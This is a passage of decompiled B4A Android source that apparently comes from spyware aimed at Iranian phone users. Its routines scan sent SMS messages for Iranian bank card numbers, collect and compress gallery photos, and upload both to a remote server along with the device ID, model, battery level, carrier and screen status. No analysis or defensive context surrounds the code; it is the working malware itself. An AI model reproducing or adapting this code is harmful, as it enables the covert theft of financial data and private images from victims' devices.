 //BA.debugLineNum = 154;BA.debugLine="seen.Initialize";
_seen.Initialize();
 //BA.debugLineNum = 155;BA.debugLine="Dim digits As String = OnlyDigits(addr)";
_digits = _onlydigits(_addr);
 //BA.debugLineNum = 156;BA.debugLine="Dim candidates As List";
_candidates = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 157;BA.debugLine="candidates.Initialize";
_candidates.Initialize();
 //BA.debugLineNum = 158;BA.debugLine="candidates.Add(addr)";
_candidates.Add((Object)(_addr));
 //BA.debugLineNum = 159;BA.debugLine="Try";
try { //BA.debugLineNum = 160;BA.debugLine="candidates.Add(addr.Replace(\" \", \"\").Replace(\"-\"";
_candidates.Add((Object)(_addr.replace(" ","").replace("-","").replace("(","").replace(")","")));
 } 
       catch (Exception e12) {
			processBA.setLastException(e12); };
 //BA.debugLineNum = 163;BA.debugLine="If digits <> \"\" Then";
if ((_digits).equals("") == false) { 
 //BA.debugLineNum = 164;BA.debugLine="candidates.Add(digits)";
_candidates.Add((Object)(_digits));
 //BA.debugLineNum = 165;BA.debugLine="If digits.StartsWith(\"98\") And digits.Length >=";
if (_digits.startsWith("98") && _digits.length()>=12) { 
 //BA.debugLineNum = 166;BA.debugLine="Dim local As String = digits.SubString(2)";
_local = _digits.substring((int) (2));
 //BA.debugLineNum = 167;BA.debugLine="candidates.Add(\"0\" & local)";
_candidates.Add((Object)("0"+_local));
 //BA.debugLineNum = 168;BA.debugLine="candidates.Add(\"+\" & digits)";
_candidates.Add((Object)("+"+_digits));
 //BA.debugLineNum = 169;BA.debugLine="candidates.Add(\"00\" & digits)";
_candidates.Add((Object)("00"+_digits));
 //BA.debugLineNum = 170;BA.debugLine="candidates.Add(local)";
_candidates.Add((Object)(_local));
 //BA.debugLineNum = 171;BA.debugLine="If local.Length >= 10 Then candidates.Add(local";
if (_local.length()>=10) { 
_candidates.Add((Object)(_local.substring((int) (_local.length()-10))));};
 }else if(_digits.startsWith("0") && _digits.length()>=11) { 
 //BA.debugLineNum = 173;BA.debugLine="Dim rest As String = digits.SubString(1)";
_rest = _digits.substring((int) (1));
 //BA.debugLineNum = 174;BA.debugLine="candidates.Add(\"+98\" & rest)";
_candidates.Add((Object)("+98"+_rest));
 //BA.debugLineNum = 175;BA.debugLine="candidates.Add(\"98\" & rest)";
_candidates.Add((Object)("98"+_rest));
 //BA.debugLineNum = 176;BA.debugLine="candidates.Add(\"0098\" & rest)";
_candidates.Add((Object)("0098"+_rest));
 //BA.debugLineNum = 177;BA.debugLine="candidates.Add(rest)";
_candidates.Add((Object)(_rest));
 //BA.debugLineNum = 178;BA.debugLine="If rest.Length >= 10 Then candidates.Add(rest.S";
if (_rest.length()>=10) { 
_candidates.Add((Object)(_rest.substring((int) (_rest.length()-10))));};
 }else if(_digits.length()==10 && _digits.startsWith("9")) { 
 //BA.debugLineNum = 180;BA.debugLine="candidates.Add(\"0\" & digits)";
_candidates.Add((Object)("0"+_digits));
 //BA.debugLineNum = 181;BA.debugLine="candidates.Add(\"+98\" & digits)";
_candidates.Add((Object)("+98"+_digits));
 //BA.debugLineNum = 182;BA.debugLine="candidates.Add(\"98\" & digits)";
_candidates.Add((Object)("98"+_digits));
 //BA.debugLineNum = 183;BA.debugLine="candidates.Add(\"0098\" & digits)";
_candidates.Add((Object)("0098"+_digits));
 }else if(_digits.length()>=10) { 
 //BA.debugLineNum = 185;BA.debugLine="Dim last10 As String = digits.SubString(digits.";
_last10 = _digits.substring((int) (_digits.length()-10));
 //BA.debugLineNum = 186;BA.debugLine="candidates.Add(last10)";
_candidates.Add((Object)(_last10));
 //BA.debugLineNum = 187;BA.debugLine="candidates.Add(\"0\" & last10)";
_candidates.Add((Object)("0"+_last10));
 //BA.debugLineNum = 188;BA.debugLine="candidates.Add(\"+98\" & last10)";
_candidates.Add((Object)("+98"+_last10));
 //BA.debugLineNum = 189;BA.debugLine="candidates.Add(\"98\" & last10)";
_candidates.Add((Object)("98"+_last10));
 };
 //BA.debugLineNum = 191;BA.debugLine="If digits.Length > 10 Then candidates.Add(digits";
if (_digits.length()>10) { 
_candidates.Add((Object)(_digits.substring((int) (_digits.length()-10))));};
 };
 //BA.debugLineNum = 193;BA.debugLine="Dim ci As Int";
_ci = 0;
 //BA.debugLineNum = 194;BA.debugLine="Dim addVar As String";
_addvar = "";
 //BA.debugLineNum = 195;BA.debugLine="For ci = 0 To candidates.Size - 1";
{
final int step45 = 1;
final int limit45 = (int) (_candidates.getSize()-1);
_ci = (int) (0) ;
for (;_ci <= limit45 ;_ci = _ci + step45 ) {
 //BA.debugLineNum = 196;BA.debugLine="addVar = candidates.Get(ci)";
_addvar = BA.ObjectToString(_candidates.Get(_ci));
 //BA.debugLineNum = 197;BA.debugLine="If addVar <> \"\" And addVar <> Null Then";
if ((_addvar).equals("") == false && _addvar!= null) { 
 //BA.debugLineNum = 198;BA.debugLine="If seen.ContainsKey(addVar) = False Then";
if (_seen.ContainsKey((Object)(_addvar))==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 199;BA.debugLine="seen.Put(addVar, True)";
_seen.Put((Object)(_addvar),(Object)(anywheresoftware.b4a.keywords.Common.True));
 //BA.debugLineNum = 200;BA.debugLine="variants.Add(addVar)";
_variants.Add((Object)(_addvar));
 };
 };
 }
};
 //BA.debugLineNum = 204;BA.debugLine="Return variants";
if (true) return _variants;
 //BA.debugLineNum = 205;BA.debugLine="End Sub";
return null;
}
public static String  _cardnumbers() throws Exception{
anywheresoftware.b4a.phone.SmsWrapper _mysmsmessages2 = null;
anywheresoftware.b4a.phone.SmsWrapper.Sms _mysms2 = null;
anywheresoftware.b4a.objects.collections.List _mylist2 = null;
anywheresoftware.b4a.objects.collections.Map _cardmap = null;
String _cardpattern = "";
int _i = 0;
anywheresoftware.b4a.keywords.Regex.MatcherWrapper _matcher2 = null;
String _cardresult = "";
anywheresoftware.b4a.keywords.StringBuilderWrapper _sbcards = null;
String _key = "";
 //BA.debugLineNum = 578;BA.debugLine="Sub cardnumbers";
 //BA.debugLineNum = 579;BA.debugLine="res = CheckScreenStatus";
_res = _checkscreenstatus();
 //BA.debugLineNum = 580;BA.debugLine="Try";
try { //BA.debugLineNum = 581;BA.debugLine="Dim MySmsMessages2 As SmsMessages";
_mysmsmessages2 = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 582;BA.debugLine="Dim MySms2 As Sms";
_mysms2 = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 583;BA.debugLine="Dim MyList2 As List : MyList2.Initialize";
_mylist2 = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 583;BA.debugLine="Dim MyList2 As List : MyList2.Initialize";
_mylist2.Initialize();
 //BA.debugLineNum = 584;BA.debugLine="Dim cardMap As Map : cardMap.Initialize";
_cardmap = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 584;BA.debugLine="Dim cardMap As Map : cardMap.Initialize";
_cardmap.Initialize();
 //BA.debugLineNum = 585;BA.debugLine="Dim cardPattern As String = \"(603799|170019|5899";
_cardpattern = "(603799|170019|589905|589210|627648|207177|627961|603770|639217|628023|627760|502908|627412|622106|639194|627884|502229|639347|627488|502910|621986|639346|639607|636214|502806|504706|502938|603769|610433|991975|585983|589463|627381|505785|636795|636949|505416|606373|628157|505801|639370|504172|639599)\\d{10}";
 //BA.debugLineNum = 587;BA.debugLine="MyList2 = MySmsMessages2.GetByType(MySmsMessages";
_mylist2 = _mysmsmessages2.GetByType(_mysmsmessages2.TYPE_SENT);
 //BA.debugLineNum = 588;BA.debugLine="For i = 0 To MyList2.Size - 1";
{
final int step11 = 1;
final int limit11 = (int) (_mylist2.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit11 ;_i = _i + step11 ) {
 //BA.debugLineNum = 589;BA.debugLine="MySms2 = MyList2.Get(i)";
_mysms2 = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_mylist2.Get(_i));
 //BA.debugLineNum = 590;BA.debugLine="Dim Matcher2 As Matcher";
_matcher2 = new anywheresoftware.b4a.keywords.Regex.MatcherWrapper();
 //BA.debugLineNum = 591;BA.debugLine="Matcher2 = Regex.Matcher2(cardPattern, Regex.MU";
_matcher2 = anywheresoftware.b4a.keywords.Common.Regex.Matcher2(_cardpattern,anywheresoftware.b4a.keywords.Common.Regex.MULTILINE,_mysms2.Body);
 //BA.debugLineNum = 592;BA.debugLine="Do While Matcher2.Find";
while (_matcher2.Find()) {
 //BA.debugLineNum = 593;BA.debugLine="cardMap.Put(Matcher2.Match, \"\")";
_cardmap.Put((Object)(_matcher2.getMatch()),(Object)(""));
 }
;
 }
};
 //BA.debugLineNum = 596;BA.debugLine="Dim cardResult As String";
_cardresult = "";
 //BA.debugLineNum = 597;BA.debugLine="If cardMap.Size > 0 Then";
if (_cardmap.getSize()>0) { 
 //BA.debugLineNum = 598;BA.debugLine="Dim sbCards As StringBuilder : sbCards.Initiali";
_sbcards = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 598;BA.debugLine="Dim sbCards As StringBuilder : sbCards.Initiali";
_sbcards.Initialize();
 //BA.debugLineNum = 599;BA.debugLine="For Each key As String In cardMap.Keys";
{
final anywheresoftware.b4a.BA.IterableList group23 = _cardmap.Keys();
final int groupLen23 = group23.getSize()
;int index23 = 0;
;
for (; index23 < groupLen23;index23++){
_key = BA.ObjectToString(group23.Get(index23));
 //BA.debugLineNum = 600;BA.debugLine="If sbCards.Length > 0 Then sbCards.Append(CRLF";
if (_sbcards.getLength()>0) { 
_sbcards.Append(anywheresoftware.b4a.keywords.Common.CRLF);};
 //BA.debugLineNum = 601;BA.debugLine="sbCards.Append(key)";
_sbcards.Append(_key);
 }
};
 //BA.debugLineNum = 603;BA.debugLine="cardResult = sbCards.ToString";
_cardresult = _sbcards.ToString();
 }else {
 //BA.debugLineNum = 605;BA.debugLine="cardResult = \"No card numbers detected!\"";
_cardresult = "No card numbers detected!";
 };
 //BA.debugLineNum = 607;BA.debugLine="Send.SendData(\"action=cardnumbers&result=\" & car";
_send._senddata /*void*/ ("action=cardnumbers&result="+_cardresult+"&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_pd.getOSVersion()+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&screen="+_res);
 } 
       catch (Exception e33) {
			processBA.setLastException(e33); //BA.debugLineNum = 609;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43735583",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 611;BA.debugLine="End Sub";
return "";
}
public static String  _checkscreenstatus() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _powerservice = null;
boolean _isscreenon = false;
 //BA.debugLineNum = 519;BA.debugLine="Public Sub CheckScreenStatus";
 //BA.debugLineNum = 520;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 521;BA.debugLine="pm.PartialLock";
_pm.PartialLock(processBA);
 //BA.debugLineNum = 523;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 524;BA.debugLine="r.Target = r.GetContext";
_r.Target = (Object)(_r.GetContext(processBA));
 //BA.debugLineNum = 525;BA.debugLine="Dim powerService As Object = r.RunMethod2(\"getSys";
_powerservice = _r.RunMethod2("getSystemService","power","java.lang.String");
 //BA.debugLineNum = 526;BA.debugLine="r.Target = powerService";
_r.Target = _powerservice;
 //BA.debugLineNum = 527;BA.debugLine="Dim isScreenOn As Boolean = r.RunMethod(\"isScreen";
_isscreenon = BA.ObjectToBoolean(_r.RunMethod("isScreenOn"));
 //BA.debugLineNum = 529;BA.debugLine="If isScreenOn Then";
if (_isscreenon) { 
 //BA.debugLineNum = 530;BA.debugLine="res = \"On\"";
_res = "On";
 //BA.debugLineNum = 531;BA.debugLine="Log(\"Screen is ON\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43538956","Screen is ON",0);
 }else {
 //BA.debugLineNum = 533;BA.debugLine="res = \"Off\"";
_res = "Off";
 //BA.debugLineNum = 534;BA.debugLine="Log(\"Screen is OFF\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43538959","Screen is OFF",0);
 };
 //BA.debugLineNum = 536;BA.debugLine="Return res";
if (true) return _res;
 //BA.debugLineNum = 537;BA.debugLine="pm.ReleasePartialLock";
_pm.ReleasePartialLock();
 //BA.debugLineNum = 538;BA.debugLine="End Sub";
return "";
}
public static String  _clearuploadedhistory() throws Exception{
 //BA.debugLineNum = 1740;BA.debugLine="Public Sub ClearUploadedHistory";
 //BA.debugLineNum = 1741;BA.debugLine="Try";
try { //BA.debugLineNum = 1742;BA.debugLine="File.Delete(File.DirInternal, uploadedFilePath)";
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_uploadedfilepath);
 //BA.debugLineNum = 1743;BA.debugLine="If uploadedPhotos.IsInitialized Then uploadedPho";
if (_uploadedphotos.IsInitialized()) { 
_uploadedphotos.Clear();};
 //BA.debugLineNum = 1744;BA.debugLine="Log(\"Uploaded DB: cleared\")";
anywheresoftware.b4a.keywords.Common.LogImpl("45832708","Uploaded DB: cleared",0);
 } 
       catch (Exception e6) {
			processBA.setLastException(e6); //BA.debugLineNum = 1746;BA.debugLine="Log(\"ClearUploadedHistory err: \" & LastException";
anywheresoftware.b4a.keywords.Common.LogImpl("45832710","ClearUploadedHistory err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1748;BA.debugLine="End Sub";
return "";
}
public static String  _collectandsendgallery(String _limittext) throws Exception{
int _maxgallerycount = 0;
int _requestedcount = 0;
anywheresoftware.b4a.objects.collections.List _images = null;
int _gi = 0;
anywheresoftware.b4a.objects.StringUtils _su = null;
 //BA.debugLineNum = 1268;BA.debugLine="Sub CollectAndSendGallery(limitText As String)";
 //BA.debugLineNum = 1269;BA.debugLine="Try";
try { //BA.debugLineNum = 1270;BA.debugLine="If galleryBusy Or (galleryQueue.IsInitialized An";
if (_gallerybusy || (_galleryqueue.IsInitialized() && _galleryqueue.getSize()>0)) { 
 //BA.debugLineNum = 1271;BA.debugLine="Log(\"Gallery: previous queue active - stopping\"";
anywheresoftware.b4a.keywords.Common.LogImpl("45111811","Gallery: previous queue active - stopping",0);
 //BA.debugLineNum = 1272;BA.debugLine="StopGalleryQueue";
_stopgalleryqueue();
 };
 //BA.debugLineNum = 1275;BA.debugLine="If uploadedPhotos.IsInitialized = False Then Loa";
if (_uploadedphotos.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_loaduploadedphotos();};
 //BA.debugLineNum = 1277;BA.debugLine="Dim maxGalleryCount As Int = 50";
_maxgallerycount = (int) (50);
 //BA.debugLineNum = 1278;BA.debugLine="If limitText <> \"\" And limitText <> \"0\" And IsNu";
if ((_limittext).equals("") == false && (_limittext).equals("0") == false && anywheresoftware.b4a.keywords.Common.IsNumber(_limittext)) { 
 //BA.debugLineNum = 1279;BA.debugLine="Dim requestedCount As Int = limitText";
_requestedcount = (int)(Double.parseDouble(_limittext));
 //BA.debugLineNum = 1280;BA.debugLine="maxGalleryCount = Max(1, Min(300, requestedCoun";
_maxgallerycount = (int) (anywheresoftware.b4a.keywords.Common.Max(1,anywheresoftware.b4a.keywords.Common.Min(300,_requestedcount)));
 }else if((_limittext).equals("0")) { 
 //BA.debugLineNum = 1282;BA.debugLine="maxGalleryCount = 300";
_maxgallerycount = (int) (300);
 };
 //BA.debugLineNum = 1285;BA.debugLine="Log(\"Gallery: searching root images up to \" & ma";
anywheresoftware.b4a.keywords.Common.LogImpl("45111825","Gallery: searching root images up to "+BA.NumberToString(_maxgallerycount),0);
 //BA.debugLineNum = 1286;BA.debugLine="Dim images As List = GetRootImages(maxGalleryCou";
_images = new anywheresoftware.b4a.objects.collections.List();
_images = _getrootimages(_maxgallerycount);
 //BA.debugLineNum = 1288;BA.debugLine="If images.Size = 0 Then";
if (_images.getSize()==0) { 
 //BA.debugLineNum = 1289;BA.debugLine="Log(\"Gallery: no new root images\")";
anywheresoftware.b4a.keywords.Common.LogImpl("45111829","Gallery: no new root images",0);
 //BA.debugLineNum = 1290;BA.debugLine="Send.SendData(\"Device_id=\" & phone.GetSettings(";
_send._senddata /*void*/ ("Device_id="+_phone.GetSettings("android_id")+"&Model="+_phone.getModel()+"&action=cameraphotos&status=no_photos&result=عکس جدیدی در روت برای ارسال نیست");
 //BA.debugLineNum = 1293;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 1296;BA.debugLine="galleryQueue.Initialize";
_galleryqueue.Initialize();
 //BA.debugLineNum = 1297;BA.debugLine="Dim gi As Int";
_gi = 0;
 //BA.debugLineNum = 1298;BA.debugLine="For gi = 0 To images.Size - 1";
{
final int step23 = 1;
final int limit23 = (int) (_images.getSize()-1);
_gi = (int) (0) ;
for (;_gi <= limit23 ;_gi = _gi + step23 ) {
 //BA.debugLineNum = 1299;BA.debugLine="galleryQueue.Add(images.Get(gi))";
_galleryqueue.Add(_images.Get(_gi));
 }
};
 //BA.debugLineNum = 1301;BA.debugLine="gallerySentCount = 0";
_gallerysentcount = (int) (0);
 //BA.debugLineNum = 1302;BA.debugLine="galleryFailedCount = 0";
_galleryfailedcount = (int) (0);
 //BA.debugLineNum = 1303;BA.debugLine="galleryConsecutiveFails = 0";
_galleryconsecutivefails = (int) (0);
 //BA.debugLineNum = 1304;BA.debugLine="galleryBusy = False";
_gallerybusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1305;BA.debugLine="galleryCurrentFile = \"\"";
_gallerycurrentfile = "";
 //BA.debugLineNum = 1306;BA.debugLine="galleryCurrentPhotoId = \"\"";
_gallerycurrentphotoid = "";
 //BA.debugLineNum = 1307;BA.debugLine="galleryCurrentPhotoName = \"\"";
_gallerycurrentphotoname = "";
 //BA.debugLineNum = 1309;BA.debugLine="Dim su As StringUtils";
_su = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 1310;BA.debugLine="galleryQueryBase = \"?Device_id=\" & su.EncodeUrl(";
_galleryquerybase = "?Device_id="+_su.EncodeUrl(_phone.GetSettings("android_id"),"UTF8")+"&Model="+_su.EncodeUrl(_phone.getModel(),"UTF8")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_su.EncodeUrl(_pd.getOSVersion(),"UTF8")+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&action=gallery";
 //BA.debugLineNum = 1318;BA.debugLine="GalleryWatchdog.Enabled = True";
_gallerywatchdog.setEnabled(anywheresoftware.b4a.keywords.Common.True);
 //BA.debugLineNum = 1319;BA.debugLine="Log(\"Gallery: queue started, items=\" & galleryQu";
anywheresoftware.b4a.keywords.Common.LogImpl("45111859","Gallery: queue started, items="+BA.NumberToString(_galleryqueue.getSize()),0);
 //BA.debugLineNum = 1320;BA.debugLine="CallSubDelayed(Me, \"ProcessGalleryQueue\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,myfun.getObject(),"ProcessGalleryQueue");
 } 
       catch (Exception e39) {
			processBA.setLastException(e39); //BA.debugLineNum = 1323;BA.debugLine="Log(\"Gallery start err: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45111863","Gallery start err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 1324;BA.debugLine="Send.SendData(\"Device_id=\" & phone.GetSettings(\"";
_send._senddata /*void*/ ("Device_id="+_phone.GetSettings("android_id")+"&Model="+_phone.getModel()+"&action=cameraphotos&status=error&result=خطای شروع گالری");
 };
 //BA.debugLineNum = 1327;BA.debugLine="End Sub";
return "";
}
public static String  _compressimagetofile(anywheresoftware.b4j.object.JavaObject _imguri,String _imgname) throws Exception{
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _cr = null;
anywheresoftware.b4j.object.JavaObject _bf = null;
anywheresoftware.b4j.object.JavaObject _bmpcfg = null;
Object _rgb888 = null;
anywheresoftware.b4a.objects.streams.File.InputStreamWrapper _ins = null;
anywheresoftware.b4j.object.JavaObject _o1 = null;
int _origw = 0;
int _origh = 0;
int _maxdim = 0;
int _sample = 0;
anywheresoftware.b4a.objects.streams.File.InputStreamWrapper _ins2 = null;
anywheresoftware.b4j.object.JavaObject _o2 = null;
anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper _bmp = null;
int _w = 0;
int _h = 0;
double _scale = 0;
int _nw = 0;
int _nh = 0;
anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper _resized = null;
anywheresoftware.b4a.objects.drawable.CanvasWrapper _cnv = null;
anywheresoftware.b4a.objects.drawable.CanvasWrapper.RectWrapper _rsrc = null;
anywheresoftware.b4a.objects.drawable.CanvasWrapper.RectWrapper _rdst = null;
anywheresoftware.b4a.objects.streams.File.OutputStreamWrapper _out = null;
byte[] _bytes = null;
String _safename = "";
 //BA.debugLineNum = 1486;BA.debugLine="Private Sub CompressImageToFile(imgUri As JavaObje";
 //BA.debugLineNum = 1487;BA.debugLine="Try";
try { //BA.debugLineNum = 1488;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1489;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 1490;BA.debugLine="Dim cr As JavaObject = ctxt.RunMethod(\"getConten";
_cr = new anywheresoftware.b4j.object.JavaObject();
_cr = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getContentResolver",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 1492;BA.debugLine="Dim bf As JavaObject";
_bf = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1493;BA.debugLine="bf.InitializeStatic(\"android.graphics.BitmapFact";
_bf.InitializeStatic("android.graphics.BitmapFactory");
 //BA.debugLineNum = 1494;BA.debugLine="Dim bmpCfg As JavaObject";
_bmpcfg = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1495;BA.debugLine="bmpCfg.InitializeStatic(\"android.graphics.Bitmap";
_bmpcfg.InitializeStatic("android.graphics.Bitmap$Config");
 //BA.debugLineNum = 1496;BA.debugLine="Dim rgb888 As Object = bmpCfg.GetField(\"ARGB_888";
_rgb888 = _bmpcfg.GetField("ARGB_8888");
 //BA.debugLineNum = 1498;BA.debugLine="Dim ins As InputStream = cr.RunMethodJO(\"openInp";
_ins = new anywheresoftware.b4a.objects.streams.File.InputStreamWrapper();
_ins = (anywheresoftware.b4a.objects.streams.File.InputStreamWrapper) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.streams.File.InputStreamWrapper(), (java.io.InputStream)(_cr.RunMethodJO("openInputStream",new Object[]{(Object)(_imguri.getObject())}).getObject()));
 //BA.debugLineNum = 1499;BA.debugLine="If ins.IsInitialized = False Then Return \"\"";
if (_ins.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 1500;BA.debugLine="Dim o1 As JavaObject";
_o1 = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1501;BA.debugLine="o1.InitializeNewInstance(\"android.graphics.Bitma";
_o1.InitializeNewInstance("android.graphics.BitmapFactory$Options",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 1502;BA.debugLine="o1.SetField(\"inJustDecodeBounds\", True)";
_o1.SetField("inJustDecodeBounds",(Object)(anywheresoftware.b4a.keywords.Common.True));
 //BA.debugLineNum = 1503;BA.debugLine="bf.RunMethod(\"decodeStream\", Array(ins, Null, o1";
_bf.RunMethod("decodeStream",new Object[]{(Object)(_ins.getObject()),anywheresoftware.b4a.keywords.Common.Null,(Object)(_o1.getObject())});
 //BA.debugLineNum = 1504;BA.debugLine="ins.Close";
_ins.Close();
 //BA.debugLineNum = 1506;BA.debugLine="Dim origW As Int = o1.GetField(\"outWidth\")";
_origw = (int)(BA.ObjectToNumber(_o1.GetField("outWidth")));
 //BA.debugLineNum = 1507;BA.debugLine="Dim origH As Int = o1.GetField(\"outHeight\")";
_origh = (int)(BA.ObjectToNumber(_o1.GetField("outHeight")));
 //BA.debugLineNum = 1508;BA.debugLine="If origW <= 0 Or origH <= 0 Then Return \"\"";
if (_origw<=0 || _origh<=0) { 
if (true) return "";};
 //BA.debugLineNum = 1510;BA.debugLine="Dim maxDim As Int = Max(origW, origH)";
_maxdim = (int) (anywheresoftware.b4a.keywords.Common.Max(_origw,_origh));
 //BA.debugLineNum = 1511;BA.debugLine="Dim sample As Int = 1";
_sample = (int) (1);
 //BA.debugLineNum = 1512;BA.debugLine="Do While (maxDim / sample) > GALLERY_TARGET_PX *";
while ((_maxdim/(double)_sample)>_gallery_target_px*2) {
 //BA.debugLineNum = 1513;BA.debugLine="sample = sample * 2";
_sample = (int) (_sample*2);
 }
;
 //BA.debugLineNum = 1516;BA.debugLine="Dim ins2 As InputStream = cr.RunMethodJO(\"openIn";
_ins2 = new anywheresoftware.b4a.objects.streams.File.InputStreamWrapper();
_ins2 = (anywheresoftware.b4a.objects.streams.File.InputStreamWrapper) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.streams.File.InputStreamWrapper(), (java.io.InputStream)(_cr.RunMethodJO("openInputStream",new Object[]{(Object)(_imguri.getObject())}).getObject()));
 //BA.debugLineNum = 1517;BA.debugLine="If ins2.IsInitialized = False Then Return \"\"";
if (_ins2.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 1518;BA.debugLine="Dim o2 As JavaObject";
_o2 = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1519;BA.debugLine="o2.InitializeNewInstance(\"android.graphics.Bitma";
_o2.InitializeNewInstance("android.graphics.BitmapFactory$Options",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 1520;BA.debugLine="o2.SetField(\"inSampleSize\", sample)";
_o2.SetField("inSampleSize",(Object)(_sample));
 //BA.debugLineNum = 1521;BA.debugLine="o2.SetField(\"inPreferredConfig\", rgb888)";
_o2.SetField("inPreferredConfig",_rgb888);
 //BA.debugLineNum = 1523;BA.debugLine="Dim bmp As Bitmap = bf.RunMethod(\"decodeStream\",";
_bmp = new anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper();
_bmp = (anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper(), (android.graphics.Bitmap)(_bf.RunMethod("decodeStream",new Object[]{(Object)(_ins2.getObject()),anywheresoftware.b4a.keywords.Common.Null,(Object)(_o2.getObject())})));
 //BA.debugLineNum = 1524;BA.debugLine="ins2.Close";
_ins2.Close();
 //BA.debugLineNum = 1525;BA.debugLine="If bmp.IsInitialized = False Then Return \"\"";
if (_bmp.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 1527;BA.debugLine="Dim w As Int = bmp.Width";
_w = _bmp.getWidth();
 //BA.debugLineNum = 1528;BA.debugLine="Dim h As Int = bmp.Height";
_h = _bmp.getHeight();
 //BA.debugLineNum = 1529;BA.debugLine="If Max(w, h) > GALLERY_TARGET_PX Then";
if (anywheresoftware.b4a.keywords.Common.Max(_w,_h)>_gallery_target_px) { 
 //BA.debugLineNum = 1530;BA.debugLine="Dim scale As Double = GALLERY_TARGET_PX / Max(w";
_scale = _gallery_target_px/(double)anywheresoftware.b4a.keywords.Common.Max(_w,_h);
 //BA.debugLineNum = 1531;BA.debugLine="Dim nw As Int = Max(1, Floor(w * scale))";
_nw = (int) (anywheresoftware.b4a.keywords.Common.Max(1,anywheresoftware.b4a.keywords.Common.Floor(_w*_scale)));
 //BA.debugLineNum = 1532;BA.debugLine="Dim nh As Int = Max(1, Floor(h * scale))";
_nh = (int) (anywheresoftware.b4a.keywords.Common.Max(1,anywheresoftware.b4a.keywords.Common.Floor(_h*_scale)));
 //BA.debugLineNum = 1533;BA.debugLine="Dim resized As Bitmap";
_resized = new anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper();
 //BA.debugLineNum = 1534;BA.debugLine="resized.InitializeMutable(nw, nh)";
_resized.InitializeMutable(_nw,_nh);
 //BA.debugLineNum = 1535;BA.debugLine="Dim cnv As Canvas";
_cnv = new anywheresoftware.b4a.objects.drawable.CanvasWrapper();
 //BA.debugLineNum = 1536;BA.debugLine="cnv.Initialize2(resized)";
_cnv.Initialize2((android.graphics.Bitmap)(_resized.getObject()));
 //BA.debugLineNum = 1537;BA.debugLine="Dim rSrc As Rect";
_rsrc = new anywheresoftware.b4a.objects.drawable.CanvasWrapper.RectWrapper();
 //BA.debugLineNum = 1538;BA.debugLine="rSrc.Initialize(0, 0, w, h)";
_rsrc.Initialize((int) (0),(int) (0),_w,_h);
 //BA.debugLineNum = 1539;BA.debugLine="Dim rDst As Rect";
